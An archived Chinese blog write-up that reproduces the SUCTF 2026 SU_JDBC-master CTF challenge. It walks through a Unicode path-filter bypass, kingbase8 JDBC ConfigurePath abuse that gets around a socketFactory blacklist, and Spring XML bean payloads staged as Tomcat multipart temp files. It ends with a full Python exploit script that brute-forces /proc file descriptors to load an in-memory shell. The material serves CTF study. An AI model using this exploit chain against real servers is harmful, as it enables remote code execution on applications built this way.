---
title: 2026 SUCTF SU_JDBC-master 复现
author: Bmth
blog_name: Bmth's blog
blog_url: http://www.bmth666.cn/
source_url: http://www.bmth666.cn/2026/03/20/2026-SUCTF-SU_JDBC-master-%E5%A4%8D%E7%8E%B0
published_at: '2026-03-20'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- SUCTF
summary: SU_JDBC-master 由实战改编 证明你是jdbc大师的时候到了(PS：请在本地能够稳定获得flag的前提下再尝试线上环境) 访问/api/connection发现是一个数据库连接功能 存在拦截器com.suctf.interceptor.PathInterceptor
  检测逻辑： 匹配”suctf”这个单词，...
license: 版权归原作者所有
content_hash: sha256:fb55c22688e92c6e5bfa3f9d604dddc86ccbbab7e6308566f6e6a68f336606c1
---

> **原文标题**：2026 SUCTF SU_JDBC-master 复现
> **作者 / 博客**：Bmth（[Bmth's blog](http://www.bmth666.cn/)）
> **原文链接**：<http://www.bmth666.cn/2026/03/20/2026-SUCTF-SU_JDBC-master-%E5%A4%8D%E7%8E%B0>
> **发布日期**：2026-03-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

## SU_JDBC-master

> 由实战改编 证明你是jdbc大师的时候到了(PS：请在本地能够稳定获得flag的前提下再尝试线上环境)

访问`/api/connection`发现是一个数据库连接功能

![](./images/02.webp)

存在拦截器`com.suctf.interceptor.PathInterceptor`

![](./images/03.webp)

检测逻辑：

1. 匹配”suctf”这个单词，但允许在字母之间插入任意数量的非单词字符（包括零个）。并且不区分大小写
2. 将路径转为小写，然后检查是否包含”suctf”
3. 先将路径转为小写，然后替换掉所有不是小写字母和数字的字符（即只保留a-z和0-9），然后检查结果是否包含”suctf”

在`com.suctf.config.WebConfig`中设置了大小写不敏感

![](./images/04.webp)

参考：[Hacking GitHub’s Auth with Unicode’s Turkish Dotless ‘I’](https://dev.to/jagracey/hacking-github-s-auth-with-unicode-s-turkish-dotless-i-460n)
[一道有趣的CTF赛题-unicode引发的WebAssembly与js交互问题](https://tttang.com/archive/1434/)

我们可以通过`/%C5%BFuctf`进行绕过

接下来就走到了testConnection，通过jackson读取配置，driver默认为`org.postgresql.Driver`

```java
this.objectMapper.readValue(configurationJson, Pg.class)
```

![](./images/05.webp)

但如果我们主动传入

```json
{"driver": "com.kingbase8.Driver"}
```

则会覆盖掉之前的值，看到给出的drivers版本

- kingbase8-8.6.jar
- postgresql-42.3.6.jar

很明显postgresql不在RCE的版本范围内，剩下kingbase8，能发现它是一个基于postgresql的国产引擎，并且存在CVE-2022-21724

![](./images/06.webp)

但是在JDBC连接的时候设置了黑名单

```java
private static final List<String> ILLEGAL_PARAMETERS = Arrays.asList(new String[] { "socketFactory", "socketFactoryArg", "sslfactory", "sslhostnameverifier", "sslpasswordcallback", "authenticationPluginClassName", "loggerFile", "loggerLevel" });

private void validateJdbcUrl(String jdbcUrl) throws UnsupportedEncodingException {
  if (jdbcUrl == null || jdbcUrl.trim().isEmpty())
    throw new IllegalArgumentException("jdbcUrl is empty");
  if (jdbcUrl.trim().toLowerCase().contains(":/") || jdbcUrl.trim().toLowerCase().contains("/?"))
    throw new IllegalArgumentException("Cannot contain special characters");
  String jdbcUrlLower = jdbcUrl.toLowerCase();
  for (String illegal : ILLEGAL_PARAMETERS) {
    if (jdbcUrlLower.contains(illegal.toLowerCase()))
      throw new IllegalArgumentException("Illegal parameter: " + illegal);
  }
}
```

`com.kingbase8.Driver#connect`

![](./images/07.webp)

先看到parseURL

```java
urlServer = urlServer.substring("jdbc:kingbase8:".length());
if (urlServer.startsWith("//")) {
...
} else {
  if (defaults == null || !defaults.containsKey("PORT"))
    urlProps.setProperty("PORT", "54321");
  if (defaults == null || !defaults.containsKey("HOST"))
    urlProps.setProperty("HOST", "localhost");
  if (defaults == null || !defaults.containsKey("DBNAME"))
    urlProps.setProperty("DBNAME", URLCoder.decode(urlServer));
}
```

如果我们在URL中没有传入`//`，就会设置为默认值localhost和54321

接着看到initJDBCCONF

```java
public static Properties initJDBCCONF(Properties props) throws Exception {
  Properties p = loadPropertyFiles(KBProperty.CONFIGUREPATH.get(props), props);
  return p;
}

public static Properties loadPropertyFiles(String name, Properties props) throws IOException {
  Properties p = new Properties(props);
  File f = getFile(name);
  if (!f.exists())
    throw new IOException("Configuration file " + f.getAbsolutePath() + " does not exist. Consider adding it to specify db host and login");
  try {
    p.load(new FileInputStream(f));
  } catch (IOException ex) {
    ex.printStackTrace();
  }
  return p;
}
```

如果设置了CONFIGUREPATH，则加载配置文件覆盖之前的Properties

```java
CONFIGUREPATH("ConfigurePath", null, "Path of configuration file"),
```

所以我们可以构造URL绕过黑名单限制：

```
jdbc:kingbase8:?ConfigurePath
```

但是题目不出网，所以我们需要利⽤ Tomcat multipart 临时⽂件，发⼤体积 multipart 请求实现加载

相关文章：
[Java利用无外网（下）：ClassPathXmlApplicationContext的不出网利用](https://mp.weixin.qq.com/s/GS86e2azoF5AdvGYQPk-7g)
[Postgresql JDBC Attack and Stuff](https://su18.org/post/postgresql-jdbc-attack-and-stuff/)

由于要上传两个文件，⼀个给 ConfigurePath 当配置文件，另⼀个给 FileSystemXmlApplicationContext 实现RCE

我们先使用 java-chain 生成内存马POC

![](./images/08.webp)

然后在配置文件中指定为tmp临时文件

```
socketFactory=org.springframework.context.support.FileSystemXmlApplicationContext
socketFactoryArg=file:/${catalina.home}/**/*.tmp
```

先看下临时上传的文件

![](./images/09.webp)

> 在 ClassPathXmlApplicationContext 找到全部符合的资源后，使用了 for 循环，依次解析每个资源。注意此处的 for 循环中没有 try catch。一旦某个资源解析出错，将会抛出异常，而终止解析。

正常的配置文件并不满足xml格式，会导致解析出错，这里适配一下

```xml
<?xml version="1.0" encoding="UTF-8"?>
<beans xmlns="http://www.springframework.org/schema/beans"
       xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
       xsi:schemaLocation="http://www.springframework.org/schema/beans http://www.springframework.org/schema/beans/spring-beans.xsd">

    <bean id="poc" class="java.lang.String">
        <constructor-arg value="
socketFactory=org.springframework.context.support.FileSystemXmlApplicationContext
socketFactoryArg=file:/${catalina.home}/**/*.tmp
        " />
    </bean>
</beans>
```

依次上传这两个文件

![](./images/10.webp)

最后通过`jdbc:kingbase8:?ConfigurePath=/proc/8/fd/`遍历fd路径

![](./images/11.webp)

成功RCE

exp：

```python
import socket
import time
import threading
import json

HOST = 'x.x.x.x'
PORT = 8080

def send_request(payload: str, filename: str, host: str = HOST, port: int = PORT):
    """
    在独立线程中创建连接，发送 POST 请求，并无限期保持连接。
    """
    # 模板使用 .format() 占位符，方便动态填充
    template = b'''POST / HTTP/1.1
Host: {host_port}
Connection: keep-alive
Accept-Encoding: gzip, deflate
Accept: */*
Content-Type: multipart/form-data; boundary=xxxxxx
Content-Length: 1296800

--xxxxxx
Content-Disposition: form-data; name="file"; filename="{filename}"

{payload}
'''.replace(b"\n", b"\r\n")

    # 解码为字符串，进行格式化
    template_str = template.decode()
    req_str = template_str.format(
        host_port=f"{host}:{port}",
        filename=filename,
        payload=payload
    )
    request = req_str.encode()

    # 建立连接并发送请求
    sock = socket.socket()
    sock.connect((HOST, PORT))
    sock.sendall(request)

    # 保持连接：线程无限循环，socket 不会被关闭
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        # 如果线程收到中断（通常由主线程传播），关闭 socket 后退出
        sock.close()
        raise
    # 正常情况下永远不会到达这里

def blast_fd(start_fd=0, end_fd=100):
    path = "/api/connection/%C5%BFuctf"
    time.sleep(5)
    while True:
        for fd in range(start_fd, end_fd + 1):
            print("开始爆破fd:"+str(fd))
            named_pipe_path = f"/proc/8/fd/{fd}"
            payload = {
                "urlType": "jdbcUrl",
                "driver": "com.kingbase8.Driver",
                "jdbcUrl": f"jdbc:kingbase8:?ConfigurePath={named_pipe_path}",
                "username": "postgres",
                "password": "your_password",
            }
            body = json.dumps(payload).encode()

            # 构造 HTTP 请求
            request_line = f"POST {path} HTTP/1.1\r\n"
            headers = (
                f"Host: {HOST}:{PORT}\r\n"
                "Connection: close\r\n"  # 每个请求独立连接，完成后关闭
                "Content-Type: application/json\r\n"
                f"Content-Length: {len(body)}\r\n"
                "\r\n"
            ).encode()
            request = request_line.encode() + headers + body

            try:
                sock = socket.socket()
                sock.connect((HOST, PORT))
                sock.sendall(request)
                sock.close()

            except Exception as e:
                print(f"[!] fd = {fd} 请求异常: {e}")
            time.sleep(1)  # 避免请求过快

if __name__ == '__main__':
    payload1 = '''<beans
    xmlns="http://www.springframework.org/schema/beans"
    xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
       xsi:schemaLocation="http://www.springframework.org/schema/beans
                           http://www.springframework.org/schema/beans/spring-beans.xsd">
    <bean id="decoder" class="org.springframework.beans.factory.config.MethodInvokingFactoryBean">
        <property name="staticMethod" value="org.springframework.util.Base64Utils.decodeFromString"/>
        <property name="arguments">
            <list>
                <value>yv66vg......</value>
            </list>
        </property>
    </bean>
    <bean id="classLoader" class="javax.management.loading.MLet"/>
    <bean id="clazz" factory-bean="classLoader" factory-method="defineClass">
        <constructor-arg ref="decoder"/>
        <constructor-arg type="int" value="0"/>
        <constructor-arg type="int" value="9158"/>
    </bean>
    <bean factory-bean="clazz" factory-method="newInstance"/>
</beans>'''+"\n"*10
    payload2 = '''<?xml version="1.0" encoding="UTF-8"?>
<beans xmlns="http://www.springframework.org/schema/beans"
       xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
       xsi:schemaLocation="http://www.springframework.org/schema/beans http://www.springframework.org/schema/beans/spring-beans.xsd">

    <bean id="poc" class="java.lang.String">
        <constructor-arg value="
socketFactory=org.springframework.context.support.FileSystemXmlApplicationContext
socketFactoryArg=file:/${catalina.home}/**/*.tmp
        " />
    </bean>
</beans>'''+"\n"*10

    # 创建并启动线程
    t1 = threading.Thread(target=send_request, args=(payload1, 'a.txt'))
    t2 = threading.Thread(target=send_request, args=(payload2, 'b.txt'))
    t3 = threading.Thread(target=blast_fd, args=(20,50))

    t1.start()
    t2.start()
    t3.start()

    print("请求线程已启动,连接保持中...")
    try:
        # 主线程等待，保持程序运行
        t1.join()
        t2.join()
        t3.join()

    except KeyboardInterrupt:
        print("\n收到中断,程序退出")
```

**注意这里本地测试的话ip不能为127.0.0.1**

参考：
[XCTF-SUCTF2026 JDBC-master&&wms](https://fushuling.com/index.php/2026/03/17/xctf-suctf2026-jdbc-masterwms/)
